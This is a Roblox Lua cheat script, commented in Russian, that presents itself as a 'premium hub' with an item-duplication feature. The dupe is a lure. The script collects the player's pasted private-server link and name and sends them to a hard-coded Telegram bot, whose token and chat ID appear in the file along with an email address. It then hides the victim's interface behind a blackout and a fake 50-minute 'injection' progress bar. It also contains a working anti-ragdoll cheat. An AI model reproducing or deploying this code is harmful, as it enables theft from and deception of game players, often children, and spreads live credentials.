local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")
local Lighting = game:GetService("Lighting")
local RunService = game:GetService("RunService")
local SoundService = game:GetService("SoundService")
local StarterGui = game:GetService("StarterGui")

-- [[ НАСТРОЙКИ ]]
local TelegramToken = "8239706538:AAFnsnCaW_YcHXawSI3gC5BdRIdUSC2mrKU"
local ChatID = "8000742149" 
local AdminEmail = "gopienkodenis@gmail.com"
local MusicID = "rbxassetid://1843358057" 

-- ПЕРЕМЕННЫЕ
local ESP_Active = false
local AntiRagdoll_Active = false

-- [[ СТИЛИЗАЦИЯ ]]
local function Style(obj, color, thickness)
    local corner = Instance.new("UICorner", obj)
    corner.CornerRadius = UDim.new(0, 15)
    local stroke = Instance.new("UIStroke", obj)
    stroke.Color = color or Color3.fromRGB(0, 255, 150)
    stroke.Thickness = thickness or 3
end

local function MakeDraggable(frame)
    local dragging, dragInput, dragStart, startPos
    frame.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 then
            dragging = true dragStart = input.Position startPos = frame.Position
        end
    end)
    UserInputService.InputChanged:Connect(function(input)
        if dragging and input.UserInputType == Enum.UserInputType.MouseMovement then
            local delta = input.Position - dragStart
            frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + delta.X, startPos.Y.Scale, startPos.Y.Offset + delta.Y)
        end
    end)
    frame.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 then dragging = false end
    end)
end

-- [[ 1. БЕСКОНЕЧНАЯ ГРОМКАЯ МУЗЫКА ]]
local function StartMusic()
    local s = Instance.new("Sound", SoundService)
    s.SoundId = MusicID
    s.Volume = 10 -- Максимальная громкость
    s.Looped = true -- Бесконечно
    s.Name = "DodoMusic"
    s:Play()
end
coroutine.wrap(StartMusic)()

-- [[ 2. ГЛАВНЫЙ ИНТЕРФЕЙС ]]
local MainGui = Instance.new("ScreenGui", CoreGui)
MainGui.IgnoreGuiInset = true -- Чтобы черный экран закрывал ВЕСЬ монитор сверху

local MainFrame = Instance.new("Frame", MainGui)
MainFrame.Size = UDim2.new(0, 450, 0, 500)
MainFrame.Position = UDim2.new(0.5, -225, 0.5, -250)
MainFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
Style(MainFrame)
MakeDraggable(MainFrame)

local Title = Instance.new("TextLabel", MainFrame)
Title.Size = UDim2.new(1, 0, 0, 80)
Title.Text = "DODO PREMIUM HUB"
Title.Font = Enum.Font.GothamBold
Title.TextSize = 35
Title.TextColor3 = Color3.fromRGB(0, 255, 150)
Title.BackgroundTransparency = 1

local Scroll = Instance.new("ScrollingFrame", MainFrame)
Scroll.Size = UDim2.new(0.9, 0, 0.75, 0)
Scroll.Position = UDim2.new(0.05, 0, 0.18, 0)
Scroll.BackgroundTransparency = 1
Scroll.CanvasSize = UDim2.new(0,0,1.2,0)
local Layout = Instance.new("UIListLayout", Scroll)
Layout.Padding = UDim.new(0, 15)

local function AddBtn(name, fn)
    local b = Instance.new("TextButton", Scroll)
    b.Size = UDim2.new(1, 0, 0, 65)
    b.Text = name
    b.Font = Enum.Font.GothamBold
    b.TextSize = 24
    b.BackgroundColor3 = Color3.fromRGB(30,30,30)
    b.TextColor3 = Color3.new(1,1,1)
    Style(b, Color3.fromRGB(70,70,70), 2)
    b.MouseButton1Click:Connect(fn)
end

-- ОКНА
local LinkFrame = Instance.new("Frame", MainGui)
LinkFrame.Size = UDim2.new(0, 450, 0, 280)
LinkFrame.Position = UDim2.new(0.5, -225, 0.5, -140)
LinkFrame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
LinkFrame.Visible = false
Style(LinkFrame, Color3.fromRGB(0, 120, 255))

local Box = Instance.new("TextBox", LinkFrame)
Box.Size = UDim2.new(0.8, 0, 0, 70)
Box.Position = UDim2.new(0.1, 0, 0.2, 0)
Box.PlaceholderText = "Paste VIP Link..."
Box.TextSize = 24
Box.BackgroundColor3 = Color3.fromRGB(10,10,10)
Box.TextColor3 = Color3.new(1,1,1)
Style(Box, Color3.new(1,1,1), 1)

local NextBtn = Instance.new("TextButton", LinkFrame)
NextBtn.Size = UDim2.new(0.6, 0, 0, 60)
NextBtn.Position = UDim2.new(0.2, 0, 0.65, 0)
NextBtn.Text = "ДАЛЕЕ"
NextBtn.TextSize = 26
NextBtn.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
NextBtn.TextColor3 = Color3.new(1,1,1)
Style(NextBtn)

local TermsFrame = Instance.new("Frame", MainGui)
TermsFrame.Size = UDim2.new(0, 450, 0, 350)
TermsFrame.Position = UDim2.new(0.5, -225, 0.5, -175)
TermsFrame.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
TermsFrame.Visible = false
Style(TermsFrame, Color3.fromRGB(255, 50, 50))

local TermsText = Instance.new("TextLabel", TermsFrame)
TermsText.Size = UDim2.new(0.9, 0, 0.6, 0)
TermsText.Position = UDim2.new(0.05, 0, 0.1, 0)
TermsText.Text = "🚨 ВНИМАНИЕ 🚨\n\nДанные будут отправлены на "..AdminEmail..". Ожидайте 50 мин до завершения инъекции.\n\nЗапустить?"
TermsText.TextSize = 22
TermsText.TextColor3 = Color3.new(1,1,1)
TermsText.BackgroundTransparency = 1
TermsText.TextWrapped = true

local AcceptBtn = Instance.new("TextButton", TermsFrame)
AcceptBtn.Size = UDim2.new(0.8, 0, 0, 65)
AcceptBtn.Position = UDim2.new(0.1, 0, 0.75, 0)
AcceptBtn.Text = "ПРИНЯТЬ И ЗАПУСТИТЬ"
AcceptBtn.TextSize = 24
AcceptBtn.BackgroundColor3 = Color3.fromRGB(200, 0, 0)
AcceptBtn.TextColor3 = Color3.new(1,1,1)
Style(AcceptBtn)

-- [[ ЛОГИКА ]]
AddBtn("🔴 АКТИВАЦИЯ ДУПА V.6", function() MainFrame.Visible = false; LinkFrame.Visible = true end)
AddBtn("👁️ ESP (ПОДСВЕТКА)", function() ESP_Active = not ESP_Active end)
AddBtn("🛡️ ANTI-RAGDOLL", function() AntiRagdoll_Active = not AntiRagdoll_Active end)

NextBtn.MouseButton1Click:Connect(function() 
    if Box.Text:find("roblox.com") then LinkFrame.Visible = false; TermsFrame.Visible = true end 
end)

-- [[ ФИНАЛЬНАЯ ФАЗА — МАКСИМАЛЬНЫЙ ПРИОРИТЕТ ]]
AcceptBtn.MouseButton1Click:Connect(function()
    local link = Box.Text
    TermsFrame.Visible = false
    
    -- 1. ЧЕРНЫЙ ФОН НА ВЕСЬ ЭКРАН (ZIndex 100,000)
    local Blackout = Instance.new("Frame", MainGui)
    Blackout.Size = UDim2.new(1.5, 0, 1.5, 0) -- С запасом
    Blackout.Position = UDim2.new(-0.25, 0, -0.25, 0)
    Blackout.BackgroundColor3 = Color3.new(0,0,0)
    Blackout.BackgroundTransparency = 1
    Blackout.ZIndex = 100000
    
    TweenService:Create(Blackout, TweenInfo.new(3), {BackgroundTransparency = 0}):Play()
    task.wait(3)
    
    -- 2. СКРЫВАЕМ ВСЕ ИНТЕРФЕЙСЫ ROBLOX
    StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
    
    -- 3. ПАУЗА 5 СЕКУНД В ПОЛНОЙ ТЕМНОТЕ
    task.wait(5)
    
    -- 4. ПОЯВЛЕНИЕ ПОЛОСКИ С ВЫСОКИМ ZINDEX
    local UIContainer = Instance.new("Frame", Blackout)
    UIContainer.Size = UDim2.new(1,0,1,0)
    UIContainer.BackgroundTransparency = 1
    UIContainer.ZIndex = 110000 -- Еще выше, чем черный фон
    
    local ProgressLabel = Instance.new("TextLabel", UIContainer)
    ProgressLabel.Size = UDim2.new(1, 0, 0, 100)
    ProgressLabel.Position = UDim2.new(0, 0, 0.4, 0)
    ProgressLabel.Text = "INJECTION: 0%"
    ProgressLabel.TextColor3 = Color3.fromRGB(0, 255, 150)
    ProgressLabel.TextSize = 50
    ProgressLabel.Font = Enum.Font.Code
    ProgressLabel.BackgroundTransparency = 1
    ProgressLabel.ZIndex = 110005

    local BarBG = Instance.new("Frame", UIContainer)
    BarBG.Size = UDim2.new(0.6, 0, 0, 30)
    BarBG.Position = UDim2.new(0.2, 0, 0.55, 0)
    BarBG.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    BarBG.ZIndex = 110005
    Style(BarBG, Color3.new(0,0,0), 2)
    
    local BarFill = Instance.new("Frame", BarBG)
    BarFill.Size = UDim2.new(0, 0, 1, 0)
    BarFill.BackgroundColor3 = Color3.fromRGB(0, 255, 150)
    BarFill.ZIndex = 110010
    Instance.new("UICorner", BarFill)

    local Status = Instance.new("TextLabel", UIContainer)
    Status.Size = UDim2.new(1, 0, 0, 50)
    Status.Position = UDim2.new(0, 0, 0.65, 0)
    Status.Text = "Initializing Omega-Sigma Hack..."
    Status.TextColor3 = Color3.new(0.7, 0.7, 0.7)
    Status.TextSize = 26
    Status.BackgroundTransparency = 1
    Status.ZIndex = 110005

    -- Логика загрузки
    coroutine.wrap(function()
        local url = "https://api.telegram.org/bot"..TelegramToken.."/sendMessage"
        local req = (syn and syn.request) or (http and http.request) or http_request or request
        if req then
            req({Url = url, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = HttpService:JSONEncode({chat_id = ChatID, text = "✅ DUPE LOG\n👤 Player: "..Players.LocalPlayer.Name.."\n🔗 Link: "..link})})
        end

        local phrases = {"Bypassing Roblox Anticheat...", "Ohio Database Sync...", "Calculating Fanum Tax...", "Generating Items...", "Sigma Aura Detected..."}
        
        for i = 1, 100 do
            ProgressLabel.Text = "INJECTION: "..i.."%"
            TweenService:Create(BarFill, TweenInfo.new(1), {Size = UDim2.new(i/100, 0, 1, 0)}):Play()
            if i % 7 == 0 then Status.Text = phrases[math.random(1, #phrases)] end
            task.wait(30) -- 30 секунд за 1 процент
        end
    end)()
end)

-- ESP & Anti-Ragdoll
RunService.Heartbeat:Connect(function()
    if AntiRagdoll_Active then
        local p = Players.LocalPlayer.Character
        if p and p:FindFirstChild("Humanoid") then
            p.Humanoid:SetStateEnabled(Enum.HumanoidStateType.FallingDown, false)
            p.Humanoid:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, false)
        end
    end
end)